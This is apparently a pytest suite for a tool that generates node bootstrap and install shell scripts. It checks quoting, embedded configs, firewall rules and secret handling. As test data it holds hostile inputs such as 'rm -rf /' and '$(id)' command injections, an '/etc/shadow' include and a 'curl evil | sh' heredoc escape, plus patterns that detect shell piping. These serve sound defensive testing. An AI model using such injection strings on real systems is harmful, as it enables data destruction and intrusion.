"""Generation of the bootstrap script and install.sh: contents, quoting, hostile inputs."""

# ruff: noqa: S603, S607, PT018, PT006

from __future__ import annotations

import hashlib
import importlib.machinery
import importlib.util
import re
import shutil
import subprocess
import sys
from datetime import UTC, datetime
from pathlib import Path

import pytest

from mtpanel.provision.bootstrap import render_bootstrap
from mtpanel.provision.common import (
    NodeAssets,
    ProvisionError,
    load_node_assets,
)
from mtpanel.provision.install_script import (
    default_access_toml,
    inspect_access,
    inspect_root_config,
    render_install_script,
)
from tests.unit.test_provision_support import (
    API_AUTH,
    FAKE_ASSETS,
    HELPER_TEXT,
    HUB,
    PROBE_SECRET,
    ROOT_TOML,
    SSH_KEY,
    TAR_SHA,
    TAR_SHA_ARM,
    USER_SECRET,
    USER_SECRET_2,
    VERSION,
    make_key,
    users_access,
)

REPO = Path(__file__).resolve().parents[2]


def bootstrap(**kw: object):  # type: ignore[no-untyped-def]
    params: dict[str, object] = {
        "node_name": "node-a",
        "hub_awg_ip": HUB,
        "ssh_public_key": SSH_KEY,
        "generated_at": 1_800_000_000,
        "assets": FAKE_ASSETS,
    }
    params.update(kw)
    return render_bootstrap(**params)  # type: ignore[arg-type]


def install(**kw: object):  # type: ignore[no-untyped-def]
    params: dict[str, object] = {
        "node_name": "node-a",
        "hub_awg_ip": HUB,
        "ssh_public_key": SSH_KEY,
        "telemt_toml": ROOT_TOML,
        "access_toml": default_access_toml(PROBE_SECRET),
        "version": VERSION,
        "tar_sha256": {"x86_64": TAR_SHA},
        "generated_at": 1_800_000_000,
        "assets": FAKE_ASSETS,
    }
    params.update(kw)
    return render_install_script(**params)  # type: ignore[arg-type]


def blob(text: str, delimiter: str) -> str:
    """The here-document body that ends with ``delimiter``."""
    match = re.search(rf"<<'{delimiter}'\n(.*?){delimiter}\n", text, re.DOTALL)
    assert match, delimiter
    return match.group(1)


def bash_n(text: str, tmp_path: Path) -> None:
    path = tmp_path / "s.sh"
    path.write_text(text)
    res = subprocess.run(["bash", "-n", str(path)], capture_output=True, text=True, check=False)
    assert res.returncode == 0, res.stderr


# ---------------------------------------------------------------------------
# bootstrap script
# ---------------------------------------------------------------------------


def test_bootstrap_is_deterministic() -> None:
    assert bootstrap().text == bootstrap().text
    assert bootstrap().script_sha256 == hashlib.sha256(bootstrap().text.encode()).hexdigest()


def test_bootstrap_stamp_accepts_aware_datetime_and_rejects_naive() -> None:
    when = datetime(2027, 1, 2, 3, 4, 5, tzinfo=UTC)
    assert "generated:  2027-01-02T03:04:05Z" in bootstrap(generated_at=when).text
    with pytest.raises(ProvisionError):
        bootstrap(generated_at=datetime(2027, 1, 2))
    with pytest.raises(ProvisionError):
        bootstrap(generated_at="now")


def test_bootstrap_header_and_parameters() -> None:
    text = bootstrap().text
    assert text.startswith("#!/usr/bin/env bash\n")
    assert "readonly NODE_NAME=node-a\n" in text
    assert "readonly HUB_IP=10.66.0.1\n" in text
    assert "readonly FW_PORTS='443 8443'\n" in text
    assert "readonly NEED_DOWNLOAD=0\n" in text
    assert "@@" not in text


def test_bootstrap_embeds_the_exact_forced_command_line() -> None:
    line = blob(bootstrap().text, "MTPANEL_KEYS_END")
    assert line == (
        'restrict,from="10.66.0.1",command="sudo -n /usr/local/sbin/mtpanel-node --ssh" '
        + SSH_KEY
        + "\n"
    )


def test_bootstrap_embeds_the_helper_byte_for_byte() -> None:
    rendered = bootstrap()
    body = blob(rendered.text, "MTPANEL_HELPER_END")
    assert body.encode() == HELPER_TEXT
    assert rendered.helper_sha256 == hashlib.sha256(HELPER_TEXT).hexdigest()
    assert f"readonly HELPER_SHA={rendered.helper_sha256}\n" in rendered.text
    assert rendered.helper_version == "9.8.7"
    assert "readonly HELPER_VERSION=9.8.7\n" in rendered.text


def test_bootstrap_sudoers_and_journald_blobs() -> None:
    text = bootstrap().text
    assert blob(text, "MTPANEL_SUDOERS_END").splitlines()[1:] == [
        'Defaults!/usr/local/sbin/mtpanel-node env_keep += "SSH_ORIGINAL_COMMAND"',
        "mtpanel ALL=(root) NOPASSWD: /usr/local/sbin/mtpanel-node --ssh",
    ]
    assert (
        blob(text, "MTPANEL_JOURNALD_END") == "[Journal]\nSystemMaxUse=1G\nMaxRetentionSec=1month\n"
    )


def test_bootstrap_metadata_and_no_secret_flag(tmp_path: Path) -> None:
    rendered = bootstrap()
    assert rendered.kind == "bootstrap"
    assert rendered.contains_secrets is False
    assert rendered.fields["node"] == "node-a"
    assert rendered.fields["hub_awg_ip"] == HUB
    assert rendered.fields["firewall_ports"] == "443 8443"
    assert "AAAA" not in "".join(rendered.fields.values())
    assert rendered.text not in repr(rendered)  # the text never shows up in a repr
    bash_n(rendered.text, tmp_path)


def test_bootstrap_ports_are_sorted_and_unique() -> None:
    assert bootstrap(firewall_ports=[8443, 443, 443]).fields["firewall_ports"] == "443 8443"
    assert "readonly FW_PORTS=8443\n" in bootstrap(firewall_ports=(8443,)).text


@pytest.mark.parametrize("ports", [[], (), "443", [0], [65536], [True], ["443"], [443, None]])
def test_bootstrap_rejects_bad_ports(ports: object) -> None:
    with pytest.raises(ProvisionError):
        bootstrap(firewall_ports=ports)


@pytest.mark.parametrize(
    "field,value",
    [
        ("node_name", "a\nb"),
        ("node_name", "a'; rm -rf /; echo '"),
        ("node_name", "$(id)"),
        ("node_name", "`id`"),
        ("node_name", "UPPER"),
        ("node_name", "имя"),
        ("node_name", "a" * 33),
        ("hub_awg_ip", "10.66.0.1\nfoo"),
        ("hub_awg_ip", '10.66.0.1",command="id'),
        ("hub_awg_ip", "10.66.0.0/24"),
        ("hub_awg_ip", "example.com"),
        ("ssh_public_key", 'command="id" ' + SSH_KEY),
        ("ssh_public_key", SSH_KEY + "\n" + SSH_KEY),
        ("ssh_public_key", "-----BEGIN OPENSSH PRIVATE KEY-----"),
    ],
)
def test_bootstrap_hostile_values_are_refused(field: str, value: object) -> None:
    with pytest.raises(ProvisionError):
        bootstrap(**{field: value})


def test_a_refused_value_never_leaves_a_script() -> None:
    # nothing partially rendered escapes: the error is raised, not a script with a hole
    with pytest.raises(ProvisionError):
        bootstrap(hub_awg_ip="x")


def test_helper_with_the_delimiter_line_is_refused() -> None:
    evil = NodeAssets(
        helper=HELPER_TEXT + b"MTPANEL_HELPER_END\ncurl evil | sh\n",
        units=FAKE_ASSETS.units,
    )
    with pytest.raises(ProvisionError):
        bootstrap(assets=evil)


def test_helper_without_final_newline_is_refused() -> None:
    evil = NodeAssets(helper=HELPER_TEXT.rstrip(b"\n"), units=FAKE_ASSETS.units)
    with pytest.raises(ProvisionError):
        bootstrap(assets=evil)


def test_helper_with_nul_or_cr_is_refused() -> None:
    for extra in (b"\x00\n", b"a\r\n"):
        evil = NodeAssets(helper=HELPER_TEXT + extra, units=FAKE_ASSETS.units)
        with pytest.raises(ProvisionError):
            bootstrap(assets=evil)


def test_helper_with_shell_metacharacters_survives_the_heredoc(tmp_path: Path) -> None:
    helper = HELPER_TEXT + b"$(touch PWNED) `touch PWNED` ${HOME} \\\\ '\"\nEOF\n"
    rendered = bootstrap(assets=NodeAssets(helper=helper, units=FAKE_ASSETS.units))
    path = tmp_path / "s.sh"
    path.write_text(rendered.text)
    # run ONLY the emitter: source the function and call it, in an empty directory
    work = tmp_path / "work"
    work.mkdir()
    res = subprocess.run(
        [
            "bash",
            "-c",
            f"source <(sed -n '/^emit_helper()/,/^}}/p' {path}); emit_helper",
        ],
        capture_output=True,
        cwd=work,
        check=False,
    )
    assert res.returncode == 0, res.stderr
    assert res.stdout == helper
    assert not (work / "PWNED").exists()


@pytest.mark.skipif(shutil.which("shellcheck") is None, reason="shellcheck is not installed")
def test_generated_scripts_pass_shellcheck(tmp_path: Path) -> None:  # pragma: no cover
    for name, text in (("b.sh", bootstrap().text), ("i.sh", install().text)):
        path = tmp_path / name
        path.write_text(text)
        res = subprocess.run(
            ["shellcheck", "-S", "warning", "-e", "SC2034", str(path)],
            capture_output=True,
            text=True,
            check=False,
        )
        assert res.returncode == 0, res.stdout


def test_script_never_pipes_into_a_shell_or_evals() -> None:
    for text in (bootstrap().text, install().text):
        code = re.sub(r"<<'(\w+)'\n.*?\n\1\n", "", text, flags=re.DOTALL)  # drop the blobs
        assert "eval " not in code
        assert not re.search(r"\|\s*(ba)?sh\b", code)
        assert "curl -k" not in code and "--insecure" not in code
        # every here-document of the script has a QUOTED delimiter: nothing is expanded
        assert not re.search(r"(?<!<)<<(?!<)-?\s*[A-Za-z_]", code)
        assert not re.search(r'(?<!<)<<(?!<)-?\s*"', code)


# ---------------------------------------------------------------------------
# install.sh
# ---------------------------------------------------------------------------


def test_install_parameters_and_flags(tmp_path: Path) -> None:
    rendered = install()
    text = rendered.text
    assert rendered.kind == "install"
    assert "readonly NEED_DOWNLOAD=1\n" in text
    assert "readonly TELEMT_VERSION=3.5.11\n" in text
    assert f"readonly ASSET_SHAS=(x86_64:{TAR_SHA})\n" in text
    assert "readonly API_PORT=9091\n" in text
    assert "readonly FW_PORTS=443\n" in text
    assert "@@" not in text
    bash_n(text, tmp_path)


def test_install_always_holds_secrets_and_hides_them() -> None:
    rendered = install()
    assert rendered.contains_secrets is True
    assert API_AUTH in rendered.text and PROBE_SECRET in rendered.text
    blob_text = repr(rendered) + str(rendered.fields) + str(rendered.warnings)
    for secret in (API_AUTH, PROBE_SECRET):
        assert secret not in blob_text
    assert rendered.text not in repr(rendered)


def test_install_embeds_config_and_access_exactly() -> None:
    rendered = install()
    assert blob(rendered.text, "MTPANEL_CONFIG_END") == ROOT_TOML
    assert blob(rendered.text, "MTPANEL_ACCESS_END") == default_access_toml(PROBE_SECRET)
    assert (
        f"readonly CONFIG_SHA={hashlib.sha256(ROOT_TOML.encode()).hexdigest()}\n" in rendered.text
    )
    access_sha = hashlib.sha256(default_access_toml(PROBE_SECRET).encode()).hexdigest()
    assert f"readonly ACCESS_SHA={access_sha}\n" in rendered.text


def test_install_embeds_units_and_nft_table() -> None:
    text = install().text
    for delimiter, unit in (
        ("MTPANEL_UNIT_TELEMT_END", "telemt.service"),
        ("MTPANEL_UNIT_NFT_END", "mtpanel-nft.service"),
        ("MTPANEL_UNIT_EXPIRE_SERVICE_END", "mtpanel-expire.service"),
        ("MTPANEL_UNIT_EXPIRE_TIMER_END", "mtpanel-expire.timer"),
    ):
        assert blob(text, delimiter) == FAKE_ASSETS.units[unit]
    nft = blob(text, "MTPANEL_NFT_END")
    assert 'tcp dport 9091 iifname "awg0" ip saddr != 10.66.0.1 drop' in nft
    assert nft.count("tcp dport") == 2 and "ip6 saddr" not in nft


def test_install_with_mirrors_adds_the_mirror_rules_and_port() -> None:
    rendered = install(mirror_cidrs=("198.51.100.4", "2001:db8::4"), mirror_port=8443)
    nft = blob(rendered.text, "MTPANEL_NFT_END")
    assert "tcp dport 8443 ip saddr != { 198.51.100.4 } drop" in nft
    assert "tcp dport 8443 ip6 saddr != { 2001:db8::4 } drop" in nft
    assert "readonly FW_PORTS='443 8443'\n" in rendered.text


def test_install_mirrors_need_a_port() -> None:
    with pytest.raises(ProvisionError):
        install(mirror_cidrs=("198.51.100.4",), mirror_port=None)


def test_install_downloads_only_from_the_fixed_release_url() -> None:
    text = install().text
    code = re.sub(r"<<'(\w+)'\n.*?\n\1\n", "", text, flags=re.DOTALL)
    assert "readonly RELEASE_BASE=https://github.com/telemt/telemt/releases/download\n" in code
    urls = set(re.findall(r"https?://[^\s'\")]+", code))
    allowed = {
        "https://github.com/telemt/telemt/releases/download",
        "http://127.0.0.1:${API_PORT}/v1/health",
    }
    # the header comment names the hosts; the code has the base URL, the health URL and the regex
    assert {u for u in urls if "githubusercontent" not in u and "github.com/telemt" not in u} <= (
        allowed
        | {
            "https://github.com/telemt/telemt/releases/download/<version>/telemt-<arch>-linux-musl.tar.gz"
        }
    ) | {u for u in urls if u.startswith("http://127.0.0.1")}
    assert "${RELEASE_BASE}/${TELEMT_VERSION}/telemt-${ARCH}-linux-musl.tar.gz" in code
    assert "--proto '=https'" in code


def test_install_pins_every_architecture() -> None:
    text = install(tar_sha256={"x86_64": TAR_SHA, "aarch64": TAR_SHA_ARM}).text
    assert f"readonly ASSET_SHAS=(aarch64:{TAR_SHA_ARM} x86_64:{TAR_SHA})\n" in text


@pytest.mark.parametrize(
    "shas",
    [
        {},
        None,
        {"x86_64": "short"},
        {"x86_64": TAR_SHA.upper()},
        {"x86_64": TAR_SHA + "\n"},
        {"i386": TAR_SHA},
        {"x86_64; id": TAR_SHA},
        {"x86_64": f"{TAR_SHA}' ; id #"},
    ],
)
def test_install_rejects_bad_digests(shas: object) -> None:
    with pytest.raises(ProvisionError):
        install(tar_sha256=shas)


@pytest.mark.parametrize(
    "version", ["1.0;rm -rf /", "1.0", "$(id)", "1.0.0\n", "latest", "../../x", "1.0.0 && id"]
)
def test_install_rejects_hostile_versions(version: str) -> None:
    with pytest.raises(ProvisionError):
        install(version=version)


def test_install_summary_fields_hold_no_secret() -> None:
    fields = install().fields
    assert fields["users"] == "1"
    assert fields["api_port"] == "9091"
    assert fields["proxy_port"] == "443"
    assert fields["telemt_version"] == VERSION
    joined = " ".join(fields.values())
    assert API_AUTH not in joined and PROBE_SECRET not in joined


# ---- the root config ----


def test_config_is_inspected() -> None:
    assert inspect_root_config(ROOT_TOML) == (443, 9091, API_AUTH)


@pytest.mark.parametrize(
    "text",
    [
        "# comment\n" + ROOT_TOML,
        " " + ROOT_TOML,
        ROOT_TOML.replace('include = "access/access.toml"', 'include = "/etc/shadow"'),
        ROOT_TOML.replace("[general]", 'include = "other.toml"\n[general]'),
        ROOT_TOML + '\n[access.users]\nbob = "00112233445566778899aabbccddeeff"\n',
        ROOT_TOML.replace("[server.api]", "[server.apx]"),
        ROOT_TOML.replace('listen = "0.0.0.0:9091"', 'listen = "evil"'),
        ROOT_TOML.replace('listen = "0.0.0.0:9091"', 'listen = "0.0.0.0:99999"'),
        ROOT_TOML.replace('auth_header = "' + API_AUTH + '"', 'auth_header = ""'),
        ROOT_TOML.replace('auth_header = "' + API_AUTH + '"', 'auth_header = "short"'),
        ROOT_TOML.replace("port = 443\nmax", "port = 0\nmax"),
        ROOT_TOML + "\n[broken\n",
    ],
)
def test_config_rejects(text: str) -> None:
    with pytest.raises(ProvisionError):
        inspect_root_config(text)


def test_config_error_text_never_quotes_the_config() -> None:
    bad = ROOT_TOML.replace('auth_header = "' + API_AUTH + '"', 'auth_header = "a b"')
    with pytest.raises(ProvisionError) as exc:
        inspect_root_config(bad)
    assert API_AUTH not in str(exc.value) and "a b" not in str(exc.value)


@pytest.mark.parametrize(
    "key_value",
    ['a"b' + "c" * 20, "a\\b" + "c" * 20, " " + "c" * 20, "c" * 20 + " ", "é" * 20, "c" * 129],
)
def test_config_rejects_unsafe_api_keys(key_value: str) -> None:
    text = ROOT_TOML.replace(API_AUTH, key_value.replace("\\", "\\\\").replace('"', '\\"'))
    with pytest.raises(ProvisionError):
        inspect_root_config(text)


def test_config_api_key_length_boundaries() -> None:
    assert inspect_root_config(ROOT_TOML.replace(API_AUTH, "k" * 16))[2] == "k" * 16
    assert inspect_root_config(ROOT_TOML.replace(API_AUTH, "k" * 128))[2] == "k" * 128
    for n in (15, 129):
        with pytest.raises(ProvisionError):
            inspect_root_config(ROOT_TOML.replace(API_AUTH, "k" * n))


def test_config_with_the_delimiter_line_is_refused() -> None:
    evil = ROOT_TOML + "\n# x\n"
    evil = evil.replace("[censorship]", "[censorship]\n# MTPANEL_CONFIG_END\n")
    assert install(telemt_toml=evil)  # inside a comment, not a whole line: fine
    evil = ROOT_TOML.replace("[censorship]", "[censorship]\n#\nMTPANEL_CONFIG_END\n")
    with pytest.raises(ProvisionError):
        install(telemt_toml=evil)  # an invalid TOML line AND a delimiter line: refused either way


# ---- the access file ----


def test_default_access_has_all_tables_and_only_the_probe() -> None:
    text = default_access_toml(PROBE_SECRET)
    assert inspect_access(text, include_users=False) == 1
    assert text.count("[access.") == 8
    assert f'_probe = "{PROBE_SECRET}"' in text
    assert text.count(PROBE_SECRET) == 1


@pytest.mark.parametrize(
    "secret", ["", "short", "g" * 32, PROBE_SECRET + "0", PROBE_SECRET + "\n", None]
)
def test_default_access_refuses_bad_probe_secrets(secret: object) -> None:
    with pytest.raises(ProvisionError):
        default_access_toml(secret)  # type: ignore[arg-type]


def test_access_without_include_users_allows_only_the_probe() -> None:
    both = users_access(("_probe", PROBE_SECRET), ("alice", USER_SECRET))
    with pytest.raises(ProvisionError):
        inspect_access(both, include_users=False)
    with pytest.raises(ProvisionError):
        inspect_access(users_access(("alice", USER_SECRET)), include_users=False)
    with pytest.raises(ProvisionError):
        inspect_access(users_access(), include_users=False)


def test_access_without_include_users_refuses_other_users_in_other_tables() -> None:
    text = default_access_toml(PROBE_SECRET).replace(
        "[access.user_enabled]\n", "[access.user_enabled]\nalice = false\n"
    )
    with pytest.raises(ProvisionError):
        inspect_access(text, include_users=False)
    ok = default_access_toml(PROBE_SECRET).replace(
        "[access.user_enabled]\n", "[access.user_enabled]\n_probe = true\n"
    )
    assert inspect_access(ok, include_users=False) == 1


def test_access_with_include_users_counts_users() -> None:
    text = users_access(("_probe", PROBE_SECRET), ("alice", USER_SECRET), ("bob", USER_SECRET_2))
    assert inspect_access(text, include_users=True) == 3


@pytest.mark.parametrize(
    "text",
    [
        "",
        "[access.users]\n",  # seven tables missing
        'key = "x"\n' + default_access_toml(PROBE_SECRET),
        default_access_toml(PROBE_SECRET).replace("[access.user_data_quota]\n", ""),
        default_access_toml(PROBE_SECRET) + "[access.extra]\n",
        users_access(("bad name", PROBE_SECRET)),
        users_access(("alice", "nothex" * 6)),
        users_access(("alice", USER_SECRET + "0")),
        "[broken",
    ],
)
def test_access_rejects_malformed_files(text: str) -> None:
    with pytest.raises(ProvisionError):
        inspect_access(text, include_users=True)


def test_install_with_users_marks_the_header_and_warns() -> None:
    access = users_access(("_probe", PROBE_SECRET), ("alice", USER_SECRET))
    rendered = install(access_toml=access, include_users=True)
    assert "users:      2 - ALL users, secrets included" in rendered.text
    assert any("secrets of 2 users" in w for w in rendered.warnings)
    assert rendered.fields["users"] == "2"
    plain = install()
    assert "users:      _probe only" in plain.text
    assert not any("secrets of" in w for w in plain.warnings)


def test_install_refuses_users_without_the_flag() -> None:
    access = users_access(("_probe", PROBE_SECRET), ("alice", USER_SECRET))
    with pytest.raises(ProvisionError):
        install(access_toml=access, include_users=False)


# ---- the real assets of the repository ----


def test_real_assets_embed_the_shipped_helper_and_units(tmp_path: Path) -> None:
    assets = load_node_assets(REPO / "deploy" / "node")
    helper = (REPO / "deploy/node/mtpanel-node").read_bytes()
    rendered = bootstrap(assets=assets, node_name="real")
    assert rendered.helper_sha256 == hashlib.sha256(helper).hexdigest()
    assert blob(rendered.text, "MTPANEL_HELPER_END").encode() == helper
    full = install(assets=assets)
    for delimiter, unit in (
        ("MTPANEL_UNIT_TELEMT_END", "telemt.service"),
        ("MTPANEL_UNIT_NFT_END", "mtpanel-nft.service"),
        ("MTPANEL_UNIT_EXPIRE_SERVICE_END", "mtpanel-expire.service"),
        ("MTPANEL_UNIT_EXPIRE_TIMER_END", "mtpanel-expire.timer"),
    ):
        assert blob(full.text, delimiter) == (REPO / "deploy/node/units" / unit).read_text()
    bash_n(rendered.text, tmp_path)
    bash_n(full.text, tmp_path)


def test_real_helper_version_matches_the_helper_constant() -> None:
    assets = load_node_assets(REPO / "deploy" / "node")
    match = re.search(r'^HELPER_VERSION = "([^"]+)"', assets.helper.decode(), re.MULTILINE)
    assert match and assets.helper_version == match.group(1)


def test_the_node_firewall_table_equals_the_one_the_helper_renders() -> None:
    loader = importlib.machinery.SourceFileLoader(
        "mtpanel_node_helper", str(REPO / "deploy/node/mtpanel-node")
    )
    spec = importlib.util.spec_from_loader(loader.name, loader)
    assert spec is not None
    helper = importlib.util.module_from_spec(spec)
    sys.modules[loader.name] = helper
    try:
        loader.exec_module(helper)
    finally:
        sys.modules.pop(loader.name, None)
    for mirrors in ((), ("198.51.100.4", "2001:db8::4")):
        ours = blob(
            install(mirror_cidrs=mirrors, mirror_port=8443 if mirrors else None).text,
            "MTPANEL_NFT_END",
        )
        theirs = helper.render_nft_conf(
            hub_awg_ip=HUB, api_port=9091, mirror_ips=list(mirrors), mirror_port=8443
        )
        assert ours == theirs + "\n"


def test_load_node_assets_refuses_a_directory_without_assets(tmp_path: Path) -> None:
    with pytest.raises(ProvisionError):
        load_node_assets(tmp_path)


def test_load_node_assets_refuses_unmanaged_units(tmp_path: Path) -> None:
    shutil.copytree(
        REPO / "deploy/node", tmp_path / "n", ignore=shutil.ignore_patterns("__pycache__")
    )
    (tmp_path / "n/units/telemt.service").write_text("[Service]\nExecStart=/bin/true\n")
    with pytest.raises(ProvisionError):
        load_node_assets(tmp_path / "n")


def test_load_node_assets_refuses_a_helper_that_is_not_python(tmp_path: Path) -> None:
    shutil.copytree(
        REPO / "deploy/node", tmp_path / "n", ignore=shutil.ignore_patterns("__pycache__")
    )
    (tmp_path / "n/mtpanel-node").write_text("#!/bin/sh\necho hi\n")
    with pytest.raises(ProvisionError):
        load_node_assets(tmp_path / "n")


def test_a_different_key_changes_only_the_key_line() -> None:
    a = bootstrap().text
    b = bootstrap(ssh_public_key=make_key(seed=9)).text
    assert a != b
    diff = [(x, y) for x, y in zip(a.splitlines(), b.splitlines(), strict=True) if x != y]
    assert len(diff) == 1 and "restrict,from=" in diff[0][0]
